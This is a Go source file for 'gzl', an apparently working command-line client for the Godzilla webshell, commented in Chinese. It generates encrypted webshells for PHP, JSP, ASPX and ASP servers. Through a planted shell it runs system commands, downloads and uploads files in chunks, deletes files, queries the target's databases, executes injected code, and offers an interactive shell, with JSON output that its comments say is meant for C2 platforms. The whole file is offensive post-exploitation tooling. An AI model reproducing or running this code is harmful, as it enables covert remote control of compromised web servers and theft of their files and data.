// gzl —— 哥斯拉（Godzilla）WebShell 客户端 / 监听器
//
// 用法示例：
//
//	gzl -u http://127.0.0.1/shell.php -p pass -k key -basics
//	gzl -u ... -p pass -k key -exec "id"
//	gzl -u ... -p pass -k key -repl
//	gzl -gen -p pass -k key -o shell.php
package main

import (
	"bufio"
	"encoding/json"
	"flag"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	"xuantong/webshelllistener/engines/godzilla/assets"
	"xuantong/webshelllistener/engines/godzilla/client"
	"xuantong/webshelllistener/engines/godzilla/codec"
	"xuantong/webshelllistener/engines/godzilla/gen"
	"xuantong/webshelllistener/engines/godzilla/payload"
)

// 分片传输相关（哥斯拉默认 1MB 一块，超过 1MB 的文件走分片）
const bigFileThreshold = 1 << 20

var (
	chunkBytes int64 = 1 << 20
	forceBig   bool

	// REPL 里 !db 设置后 !sql 复用
	replDSN  string
	replChar string
)

// jsonOut 为 true 时所有结果以 JSON 输出，方便被 C2 平台/脚本直接消费。
var jsonOut bool

func emit(v any) {
	if !jsonOut {
		return
	}
	b, err := json.MarshalIndent(v, "", "  ")
	if err != nil {
		return
	}
	fmt.Println(string(b))
}

type multiFlag []string

func (m *multiFlag) String() string     { return strings.Join(*m, ",") }
func (m *multiFlag) Set(v string) error { *m = append(*m, v); return nil }

func main() {
	var (
		url     = flag.String("u", "", "马地址，例 http://host/shell.php")
		pass    = flag.String("p", "", "密码")
		key     = flag.String("k", "", "密钥")
		cdc     = flag.String("c", "PHP_XOR_BASE64", "加密器")
		encName = flag.String("e", "auto", "字符集：auto（探测）/ UTF-8 / GBK / BIG5 …")
		ua      = flag.String("ua", "", "User-Agent")
		proxy   = flag.String("proxy", "", "代理，例 socks5://127.0.0.1:1080")
		tmo     = flag.Duration("timeout", 20*time.Second, "超时")
		insec   = flag.Bool("insecure", true, "跳过 TLS 校验")
		noBoot  = flag.Bool("no-bootstrap", false, "跳过 payload 下发")

		execCmd = flag.String("exec", "", "执行一条命令后退出")
		basics  = flag.Bool("basics", false, "打印基础信息")
		ls      = flag.String("ls", "", "列目录")
		get     = flag.String("get", "", "下载 远端:本地")
		put     = flag.String("put", "", "上传 本地:远端")
		rm      = flag.String("rm", "", "删除文件")
		closeIt = flag.Bool("close", false, "关闭会话（ASP 为 closeEx，其余为 close）")
		include = flag.String("include", "", "把本地代码存进马会话：名称:本地文件（ASP 用 Session，PHP 用 codeName）")
		runStor = flag.String("run", "", "执行 -include 存进去的代码（ASP 走 ExecuteGlobal）")

		dbDSN   = flag.String("db", "", "数据库：mysql://user:pass@host:3306/dbname（支持 sqlserver/postgresql/oracle/sqlite）")
		sqlText = flag.String("sql", "", "要执行的 SQL，@文件 可从文件读")
		sqlMode = flag.String("sql-mode", "auto", "auto/query/update")
		sqlChar = flag.String("sql-charset", "", "数据库字符集，例如 utf8mb4")
		repl    = flag.Bool("repl", false, "交互模式")

		genMode  = flag.Bool("gen", false, "只生成 PHP 马，不连接")
		out      = flag.String("o", "shell.php", "生成时的输出路径")
		list     = flag.Bool("codecs", false, "列出支持的加密器")
		asJSON   = flag.Bool("json", false, "以 JSON 输出（便于被 C2 平台调用）")
		chunkKB  = flag.Int64("chunk", 1024, "分片大小(KB)，默认 1024 即 1MB")
		bigMode  = flag.Bool("big", false, "强制走分片（不看文件大小）")
		langFlag = flag.String("lang", "", "语言：php/java/csharp（默认按加密器推断）")
	)
	var headers multiFlag
	flag.Var(&headers, "H", "附加请求头，可重复，例 -H 'X-Forwarded-For: 127.0.0.1'")
	flag.Parse()
	jsonOut = *asJSON
	if *chunkKB > 0 {
		chunkBytes = *chunkKB << 10
	}
	forceBig = *bigMode

	if *list {
		fmt.Println("可用加密器:")
		for _, n := range codec.Names() {
			fmt.Println("  " + n)
		}
		return
	}

	if *genMode {
		if *pass == "" || *key == "" {
			fatal("-gen 需要 -p 和 -k")
		}
		data, kind, codecName := genFor(*out, *pass, *key, *cdc)
		if err := os.WriteFile(*out, data, 0o644); err != nil {
			fatal("写文件失败: %v", err)
		}
		fmt.Printf("[+] 已生成 %s (%d 字节, %s)\n", *out, len(data), kind)
		fmt.Printf("    密码 = %s\n    密钥 = %s\n    派生 key = %s\n", *pass, *key, gen.PHPKey(*key))
		fmt.Printf("    加密器 = %s\n", codecName)
		return
	}

	if *url == "" || *pass == "" || *key == "" {
		flag.Usage()
		fatal("-u / -p / -k 必填")
	}

	cfg := client.Config{
		URL:       *url,
		Pass:      *pass,
		SecretKey: *key,
		Codec:     *cdc,
		Encoding:  *encName,
		Headers:   map[string]string{},
		UserAgent: *ua,
		Timeout:   *tmo,
		Proxy:     *proxy,
		Insecure:  *insec,
	}
	for _, h := range headers {
		if i := strings.Index(h, ":"); i > 0 {
			cfg.Headers[strings.TrimSpace(h[:i])] = strings.TrimSpace(h[i+1:])
		}
	}

	// 按加密器推断语言，可用 -lang 覆盖
	lang := detectLang(*cdc, *langFlag)
	prof, bootPayload, gz := langProfile(lang)
	cfg.Gzip = gz // Java/C# 的 payload 用 GZIPInputStream 读参数，必须压缩

	c, err := client.New(cfg)
	if err != nil {
		fatal("初始化失败: %v", err)
	}
	// 首次连接先下发 payload（相当于哥斯拉的“首次连接”）
	if !*noBoot && len(bootPayload) > 0 {
		c.SetPayload(bootPayload)
		if err := c.Bootstrap(); err != nil {
			fmt.Fprintf(os.Stderr, "[!] payload 下发异常（继续尝试）: %v\n", err)
		}
	}
	ph, err := payload.New(c, "UTF-8", prof) // 先用 UTF-8 建层（探测命令都是 ASCII）
	if err != nil {
		fatal("初始化 payload 失败: %v", err)
	}
	// 字符集：auto 时探测目标代码页（Windows 中文系统会得到 GBK）
	if strings.EqualFold(*encName, "auto") && ph.Profile().FixedEncoding != "" {
		// 该语言的马自带固定字符集（ASP 用 utf-8），不用管系统代码页
		if err := ph.SetEncoding(ph.Profile().FixedEncoding); err != nil {
			fatal("字符集不支持: %v", err)
		}
		if !jsonOut {
			fmt.Fprintf(os.Stderr, "[*] 目标编码: %s（%s 马固定使用该字符集）\n", ph.Profile().FixedEncoding, ph.Profile().Name)
		}
	} else if strings.EqualFold(*encName, "auto") {
		name, detail, derr := ph.DetectEncoding()
		if derr == nil {
			if err := ph.SetEncoding(name); err != nil {
				fmt.Fprintf(os.Stderr, "[!] 应用探测到的编码 %s 失败: %v\n", name, err)
			} else if !jsonOut {
				fmt.Fprintf(os.Stderr, "[*] 目标编码: %s (%s)\n", name, detail)
			}
		}
	} else if err := ph.SetEncoding(*encName); err != nil {
		fatal("字符集不支持: %v", err)
	}

	switch {
	case *basics:
		doBasics(ph)
	case *execCmd != "":
		out, err := ph.Exec(*execCmd)
		if err != nil {
			fatal("执行失败: %v", err)
		}
		if jsonOut {
			emit(map[string]any{"ok": true, "output": out})
		} else {
			fmt.Print(out)
		}
	case *ls != "":
		doLS(ph, *ls)
	case *get != "":
		doGet(ph, *get)
	case *put != "":
		doPut(ph, *put)
	case *rm != "":
		if err := ph.DeleteFile(*rm); err != nil {
			fatal("%v", err)
		}
		if jsonOut {
			emit(map[string]any{"ok": true, "deleted": *rm})
		} else {
			fmt.Println("[+] 已删除")
		}
	case *closeIt:
		if err := ph.Close(); err != nil {
			fatal("关闭失败: %v", err)
		}
		if jsonOut {
			emit(map[string]any{"ok": true, "closed": true})
		} else {
			fmt.Println("[+] 会话已关闭（马端 Session 已丢弃 payload，下次请求会自动重投）")
		}
	case *include != "":
		name, file := splitSpec(*include)
		if file == "" {
			fatal("-include 需要 名称:本地文件")
		}
		code, err := os.ReadFile(file)
		if err != nil {
			fatal("读本地代码失败: %v", err)
		}
		if err := ph.Include(name, code); err != nil {
			fatal("投放失败: %v", err)
		}
		if jsonOut {
			emit(map[string]any{"ok": true, "name": name, "bytes": len(code)})
		} else {
			fmt.Printf("[+] 已存入 %q (%d 字节, 方法=%s)\n", name, len(code), ph.Profile().IncludeMethod)
		}
	case *runStor != "":
		out, err := ph.RunStored(*runStor)
		if err != nil {
			fatal("执行失败: %v", err)
		}
		if jsonOut {
			emit(map[string]any{"ok": true, "name": *runStor, "output": out})
		} else {
			fmt.Print(out)
			if !strings.HasSuffix(out, "\n") {
				fmt.Println()
			}
		}
	case *dbDSN != "" && *sqlText != "":
		doSQL(ph, *dbDSN, *sqlText, *sqlMode, *sqlChar)
	case *repl:
		doREPL(ph)
	default:
		doBasics(ph)
	}
}

// detectLang 按加密器前缀推断语言，override 非空则优先。
func detectLang(codecName, override string) string {
	if override != "" {
		return strings.ToLower(override)
	}
	u := strings.ToUpper(codecName)
	switch {
	case strings.HasPrefix(u, "JAVA_"):
		return "java"
	case strings.HasPrefix(u, "CSHAP_"):
		return "csharp"
	case strings.HasPrefix(u, "ASP_"):
		return "asp"
	}
	return "php"
}

// langProfile 返回 语言配置 + 首包 payload + 是否需要请求 gzip。
func langProfile(lang string) (payload.Profile, []byte, bool) {
	switch lang {
	case "java":
		return payload.JavaProfile, assets.JavaPayload(), true
	case "csharp":
		return payload.CSharpProfile, assets.CSharpPayload(), true
	case "asp":
		return payload.ASPProfile, assets.ASPPayload(), false
	}
	return payload.PHPProfile, assets.PHPPayload(), false
}

// genFor 按输出扩展名 + 加密器决定生成哪种马。
func genFor(out, pass, key, codecName string) (data []byte, kind, codec string) {
	switch strings.ToLower(filepath.Ext(out)) {
	case ".jsp":
		return pickJSP(pass, key, false, codecName)
	case ".jspx":
		return pickJSP(pass, key, true, codecName)
	}
	switch strings.ToLower(filepath.Ext(out)) {
	case ".aspx", ".ashx", ".asmx":
		raw := strings.ToUpper(codecName) == "CSHAP_AES_RAW"
		suffix := strings.TrimPrefix(strings.ToLower(filepath.Ext(out)), ".")
		if strings.ToUpper(codecName) == "CSHAP_EVAL_AES_BASE64" {
			return gen.CSharpEvalShell(pass), "C# 马(eval,JScript)", "CSHAP_EVAL_AES_BASE64"
		}
		if suffix == "asmx" {
			return gen.CSharpShell(pass, key, "asmx", false), "C# 马(asmx/WebService)", "CSHAP_ASMX_AES_BASE64"
		}
		name := "CSHAP_AES_BASE64"
		kind := "C# 马(" + suffix + ")"
		if raw {
			name = "CSHAP_AES_RAW"
			kind = "C# 马(" + suffix + ",raw)"
		}
		return gen.CSharpShell(pass, key, suffix, raw), kind, name
	}
	if strings.ToLower(filepath.Ext(out)) == ".asp" {
		cls := gen.ASPClassName(codecName)
		return gen.ASPShell(pass, key, cls), "ASP 马", strings.ToUpper(codecName)
	}
	switch strings.ToUpper(codecName) {
	case "PHP_XOR_RAW":
		return gen.PHPShellRaw(pass, key), "PHP 马(raw)", "PHP_XOR_RAW"
	case "PHP_EVAL_XOR_BASE64":
		return gen.PHPShellEval(pass), "PHP 马(eval)", "PHP_EVAL_XOR_BASE64"
	}
	return gen.PHPShell(pass, key), "PHP 马", "PHP_XOR_BASE64"
}

func pickJSP(pass, key string, jspx bool, codecName string) ([]byte, string, string) {
	if strings.ToUpper(codecName) == "JAVA_AES_RAW" {
		if jspx {
			return gen.JSPShellRaw(pass, key, true), "JSPX 马(raw)", "JAVA_AES_RAW"
		}
		return gen.JSPShellRaw(pass, key, false), "JSP 马(raw)", "JAVA_AES_RAW"
	}
	if jspx {
		return gen.JSPShell(pass, key, true), "JSPX 马", "JAVA_AES_BASE64"
	}
	return gen.JSPShell(pass, key, false), "JSP 马", "JAVA_AES_BASE64"
}

// doSQL 执行 -db + -sql。
func doSQL(ph *payload.Shell, dsn, sql, mode, charset string) {
	req, err := parseDSN(dsn)
	if err != nil {
		fatal("DSN 解析失败: %v", err)
	}
	req.SQL = readSQLText(sql)
	req.Charset = charset
	switch strings.ToLower(mode) {
	case "query", "select":
		req.ExecType = "select"
	case "update":
		req.ExecType = "update"
	}

	res, err := ph.ExecSQL(req)
	if err != nil {
		fatal("执行 SQL 失败: %v", err)
	}
	if jsonOut {
		emit(map[string]any{
			"ok":      true,
			"db":      req.Type,
			"message": res.Message,
			"columns": res.Columns,
			"rows":    res.Rows,
			"count":   len(res.Rows),
		})
		return
	}
	if len(res.Columns) == 0 {
		fmt.Println(res.Message)
		return
	}
	printTable(res.Columns, res.Rows)
	fmt.Printf("(%d 行)\n", len(res.Rows))
}

// readSQLText 支持 @file 形式（方便执行多行脚本）。
func readSQLText(s string) string {
	if strings.HasPrefix(s, "@") {
		b, err := os.ReadFile(strings.TrimPrefix(s, "@"))
		if err != nil {
			fatal("读 SQL 文件失败: %v", err)
		}
		return string(b)
	}
	return s
}

// parseDSN 解析 mysql://user:pass@host:3306/dbname。
func parseDSN(dsn string) (payload.DBRequest, error) {
	u, err := url.Parse(dsn)
	if err != nil {
		return payload.DBRequest{}, err
	}
	if u.Scheme == "" {
		return payload.DBRequest{}, fmt.Errorf("DSN 缺少类型，例：mysql://root:pass@127.0.0.1:3306/test")
	}
	req := payload.DBRequest{
		Type:      strings.ToLower(u.Scheme),
		Host:      u.Hostname(),
		CurrentDB: strings.TrimPrefix(u.Path, "/"),
	}
	if u.User != nil {
		req.User = u.User.Username()
		if p, ok := u.User.Password(); ok {
			req.Pass = p
		}
	}
	req.Port = defaultPort(req.Type)
	if ps := u.Port(); ps != "" {
		n, err := strconv.Atoi(ps)
		if err != nil {
			return payload.DBRequest{}, fmt.Errorf("端口非法: %s", ps)
		}
		req.Port = n
	}
	if req.Type == "sqlite" {
		// sqlite:///var/data.db → 文件路径在 Path 里
		req.Host = u.Path
		req.CurrentDB = ""
	}
	return req, nil
}

func defaultPort(dbType string) int {
	switch dbType {
	case "mysql", "mariadb":
		return 3306
	case "postgresql", "postgres":
		return 5432
	case "sqlserver", "mssql":
		return 1433
	case "oracle":
		return 1521
	}
	return 0
}

// printTable 按显示宽度对齐打印（中文按 2 列宽算）。
func printTable(cols []string, rows [][]string) {
	widths := make([]int, len(cols))
	for i, c := range cols {
		widths[i] = displayWidth(c)
	}
	for _, r := range rows {
		for i := range cols {
			if i < len(r) {
				if w := displayWidth(r[i]); w > widths[i] {
					widths[i] = w
				}
			}
		}
	}
	line := func(cells []string) {
		var b strings.Builder
		for i := range cols {
			v := ""
			if i < len(cells) {
				v = cells[i]
			}
			b.WriteString(v)
			b.WriteString(strings.Repeat(" ", widths[i]-displayWidth(v)+2))
		}
		fmt.Println(strings.TrimRight(b.String(), " "))
	}
	line(cols)
	sep := make([]string, len(cols))
	for i := range cols {
		sep[i] = strings.Repeat("-", widths[i])
	}
	line(sep)
	for _, r := range rows {
		line(r)
	}
}

// displayWidth 估算终端显示宽度：东亚宽字符按 2 算。
func displayWidth(s string) int {
	w := 0
	for _, r := range s {
		if r >= 0x1100 && (r <= 0x115F || (r >= 0x2E80 && r <= 0xA4CF) ||
			(r >= 0xAC00 && r <= 0xD7A3) || (r >= 0xF900 && r <= 0xFAFF) ||
			(r >= 0xFE30 && r <= 0xFE6F) || (r >= 0xFF00 && r <= 0xFF60) ||
			(r >= 0xFFE0 && r <= 0xFFE6)) {
			w += 2
			continue
		}
		w++
	}
	return w
}

func fatal(f string, a ...any) {
	msg := fmt.Sprintf(f, a...)
	if jsonOut {
		b, _ := json.Marshal(map[string]any{"ok": false, "error": msg})
		fmt.Println(string(b))
	} else {
		fmt.Fprintf(os.Stderr, "%s\n", msg)
	}
	os.Exit(1)
}

func doBasics(ph *payload.Shell) {
	kv, raw, err := ph.Basics()
	if err != nil {
		fatal("%v", err)
	}
	order := []string{"FileRoot", "CurrentDir", "CurrentUser", "OsInfo", "ProcessArch", "systempdir", "canCallGzipDecode", "canCallGzipEncode"}
	keys := make([]string, 0, len(kv))
	for k := range kv {
		keys = append(keys, k)
	}
	sort.Slice(keys, func(i, j int) bool { return keys[i] < keys[j] })
	_ = order
	emit(map[string]any{"ok": true, "info": kv, "raw": raw})
	if jsonOut {
		return
	}
	fmt.Println("[+] 目标在线")
	for _, k := range keys {
		fmt.Printf("    %-18s %s\n", k, kv[k])
	}
	if len(kv) == 0 {
		fmt.Println(raw)
	}
}

func doLS(ph *payload.Shell, dir string) {
	entries, err := ph.ListDir(dir)
	if err != nil {
		fatal("列目录失败: %v", err)
	}
	if jsonOut {
		emit(map[string]any{"ok": true, "dir": dir, "entries": entries, "count": len(entries)})
		return
	}
	fmt.Printf("%-1s %-10s %-19s %12s  %s\n", "T", "权限", "修改时间", "大小", "名称")
	for _, e := range entries {
		t := "-"
		if e.IsDir {
			t = "d"
		}
		fmt.Printf("%-1s %-10s %-19s %12d  %s\n", t, e.Perm, e.Time, e.Size, e.Name)
	}
	fmt.Printf("共 %d 项\n", len(entries))
}

func doGet(ph *payload.Shell, spec string) {
	remote, local := splitSpec(spec)
	if local == "" {
		local = filepath.Base(remote)
	}

	size, sizeErr := ph.FileSize(remote)
	if sizeErr == nil && (size > bigFileThreshold || forceBig) {
		if err := downloadChunked(ph, remote, local, size); err != nil {
			fatal("分片下载失败: %v", err)
		}
		return
	}

	data, err := ph.ReadFile(remote)
	if err != nil {
		fatal("下载失败: %v", err)
	}
	if err := os.WriteFile(local, data, 0o644); err != nil {
		fatal("写本地失败: %v", err)
	}
	if jsonOut {
		emit(map[string]any{"ok": true, "remote": remote, "local": local, "bytes": len(data), "mode": "single"})
		return
	}
	fmt.Printf("[+] %s -> %s (%d 字节, 单包)\n", remote, local, len(data))
}

// downloadChunked 按 position/readByteNum 分片拉取，直接写入本地文件。
func downloadChunked(ph *payload.Shell, remote, local string, size int64) error {
	f, err := os.Create(local)
	if err != nil {
		return err
	}
	defer f.Close()

	var pos int64
	for pos < size {
		n := chunkBytes
		if rem := size - pos; rem < n {
			n = rem
		}
		chunk, err := ph.DownloadChunk(remote, pos, int(n))
		if err != nil {
			return fmt.Errorf("position=%d: %w", pos, err)
		}
		if len(chunk) == 0 {
			return fmt.Errorf("position=%d 返回空块（远端只拿到 %d/%d）", pos, pos, size)
		}
		if _, err := f.Write(chunk); err != nil {
			return err
		}
		pos += int64(len(chunk))
		progress(pos, size)
	}
	fmt.Fprintln(os.Stderr)

	if jsonOut {
		emit(map[string]any{"ok": true, "remote": remote, "local": local, "bytes": pos, "mode": "chunked", "chunk": chunkBytes})
		return nil
	}
	fmt.Printf("[+] %s -> %s (%d 字节, %d 片)\n", remote, local, pos, (pos+chunkBytes-1)/chunkBytes)
	return nil
}

func doPut(ph *payload.Shell, spec string) {
	local, remote := splitSpec(spec)
	if remote == "" {
		remote = filepath.Base(local)
	}
	data, err := os.ReadFile(local)
	if err != nil {
		fatal("读本地失败: %v", err)
	}

	if int64(len(data)) > bigFileThreshold || forceBig {
		if err := uploadChunked(ph, remote, data); err != nil {
			fatal("分片上传失败: %v", err)
		}
		return
	}

	if err := ph.UploadFile(remote, data); err != nil {
		fatal("上传失败: %v", err)
	}
	if jsonOut {
		emit(map[string]any{"ok": true, "local": local, "remote": remote, "bytes": len(data), "mode": "single"})
		return
	}
	fmt.Printf("[+] %s -> %s (%d 字节, 单包)\n", local, remote, len(data))
}

// uploadChunked 按 position 顺序写入远端文件。
//
// 注意：马端是 fopen("ab") + fseek(position)，追加模式下 position 只在
// 顺序写（从 0 开始）时等于文件末尾；覆盖一个更大的旧文件会留下尾部残字节。
func uploadChunked(ph *payload.Shell, remote string, data []byte) error {
	total := int64(len(data))

	// ASP 的 bigFileUpload 是 LoadFromFile + SaveToFile，文件不存在会直接失败；
	// PHP/Java/C# 是追加写。统一先准备一个干净的目标文件。
	if sz, err := ph.FileSize(remote); err == nil {
		if sz > 0 {
			if err := ph.DeleteFile(remote); err != nil {
				return fmt.Errorf("清理旧文件失败: %w", err)
			}
		}
	} else if err := ph.NewFile(remote); err != nil {
		return fmt.Errorf("创建目标文件失败: %w", err)
	}

	var pos int64
	for pos < total {
		n := chunkBytes
		if rem := total - pos; rem < n {
			n = rem
		}
		if err := ph.UploadChunk(remote, pos, data[pos:pos+n]); err != nil {
			return fmt.Errorf("position=%d: %w", pos, err)
		}
		pos += n
		progress(pos, total)
	}
	fmt.Fprintln(os.Stderr)

	if jsonOut {
		emit(map[string]any{"ok": true, "remote": remote, "bytes": total, "mode": "chunked", "chunk": chunkBytes})
		return nil
	}
	fmt.Printf("[+] -> %s (%d 字节, %d 片)\n", remote, total, (total+chunkBytes-1)/chunkBytes)
	return nil
}

// progress 打印百分比到 stderr（JSON 模式下也不影响 stdout）。
func progress(done, total int64) {
	if total <= 0 {
		return
	}
	pct := float64(done) * 100 / float64(total)
	fmt.Fprintf(os.Stderr, "\r    %5.1f%%  %d/%d 字节", pct, done, total)
}

func splitSpec(s string) (string, string) {
	// 规则：跳过 Windows 盘符的冒号（如 C:// 的冒号），取之后第一个冒号作分隔。
	for i := 0; i < len(s); i++ {
		if s[i] != ':' {
			continue
		}
		if i == 1 && len(s) > 2 && (s[2] == '\\' || s[2] == '/') {
			continue // 盘符
		}
		if i == len(s)-1 {
			return s, ""
		}
		return s[:i], s[i+1:]
	}
	return s, ""
}

func doREPL(ph *payload.Shell) {
	sc := bufio.NewScanner(os.Stdin)
	sc.Buffer(make([]byte, 0, 64*1024), 1<<20)
	cur := ""
	fmt.Println("[*] 交互模式：直接输入命令走 execCommand；!help 看帮助，!exit 退出")
	for {
		prompt := "gzl> "
		if cur != "" {
			prompt = "gzl:" + cur + "> "
		}
		fmt.Print(prompt)
		if !sc.Scan() {
			return
		}
		line := strings.TrimSpace(sc.Text())
		if line == "" {
			continue
		}
		switch {
		case line == "!exit" || line == "!quit":
			return
		case line == "!help":
			fmt.Print(replHelp)
		case line == "!basics":
			doBasics(ph)
		case strings.HasPrefix(line, "!cd"):
			d := strings.TrimSpace(strings.TrimPrefix(line, "!cd"))
			if d == "" {
				cur = ""
			} else {
				cur = d
			}
		case strings.HasPrefix(line, "!ls"):
			d := strings.TrimSpace(strings.TrimPrefix(line, "!ls"))
			if d == "" {
				d = cur
			}
			doLS(ph, d)
		case strings.HasPrefix(line, "!get "):
			spec := strings.TrimSpace(strings.TrimPrefix(line, "!get "))
			doGet(ph, spec)
		case strings.HasPrefix(line, "!put "):
			spec := strings.TrimSpace(strings.TrimPrefix(line, "!put "))
			doPut(ph, spec)
		case strings.HasPrefix(line, "!db "):
			replDSN = strings.TrimSpace(strings.TrimPrefix(line, "!db "))
			fmt.Printf("[+] 已设置数据库: %s\n", replDSN)
		case strings.HasPrefix(line, "!sql "):
			if replDSN == "" {
				fmt.Println("[-] 先用 !db <dsn> 设置数据库")
				continue
			}
			stmt := strings.TrimSpace(strings.TrimPrefix(line, "!sql "))
			req, err := parseDSN(replDSN)
			if err != nil {
				fmt.Println("[-] DSN 解析失败:", err)
				continue
			}
			req.SQL = stmt
			req.Charset = replChar
			res, err := ph.ExecSQL(req)
			if err != nil {
				fmt.Println("[-]", err)
				continue
			}
			if len(res.Columns) == 0 {
				fmt.Println(res.Message)
			} else {
				printTable(res.Columns, res.Rows)
				fmt.Printf("(%d 行)\n", len(res.Rows))
			}
		case line == "!close":
			if err := ph.Close(); err != nil {
				fmt.Println("[-]", err)
			} else {
				fmt.Println("[+] 会话已关闭")
			}
		case strings.HasPrefix(line, "!include "):
			name, file := splitSpec(strings.TrimSpace(strings.TrimPrefix(line, "!include ")))
			code, err := os.ReadFile(file)
			if err != nil {
				fmt.Println("[-] 读本地代码失败:", err)
				continue
			}
			if err := ph.Include(name, code); err != nil {
				fmt.Println("[-]", err)
			} else {
				fmt.Printf("[+] 已存入 %q (%d 字节)\n", name, len(code))
			}
		case strings.HasPrefix(line, "!run "):
			out, err := ph.RunStored(strings.TrimSpace(strings.TrimPrefix(line, "!run ")))
			if err != nil {
				fmt.Println("[-]", err)
				continue
			}
			fmt.Print(out)
			if !strings.HasSuffix(out, "\n") {
				fmt.Println()
			}
		case strings.HasPrefix(line, "!rm "):
			p := strings.TrimSpace(strings.TrimPrefix(line, "!rm "))
			if err := ph.DeleteFile(p); err != nil {
				fmt.Println("[-]", err)
			} else {
				fmt.Println("[+] 已删除")
			}
		default:
			out, err := ph.Exec(line)
			if err != nil {
				fmt.Println("[-]", err)
				continue
			}
			fmt.Print(out)
			if !strings.HasSuffix(out, "\n") {
				fmt.Println()
			}
		}
	}
}

const replHelp = `命令：
  <任意文本>              作为系统命令执行
  !basics                 目标基础信息
  !cd <dir>               记录当前目录（!cd 清空）
  !ls [dir]               列目录
  !get <远端>[:<本地>]     下载
  !put <本地>[:<远端>]     上传
  !rm <路径>              删除文件
  !db <dsn>               设置数据库，例 mysql://user:pass@host:3306/db
  !sql <语句>             对 !db 设置的库执行 SQL
  !close                  关闭会话（ASP closeEx / 其余 close）
  !include 名称:文件       把本地代码存进马会话
  !run 名称                执行已存入的代码（ASP ExecuteGlobal）
  !help / !exit
`
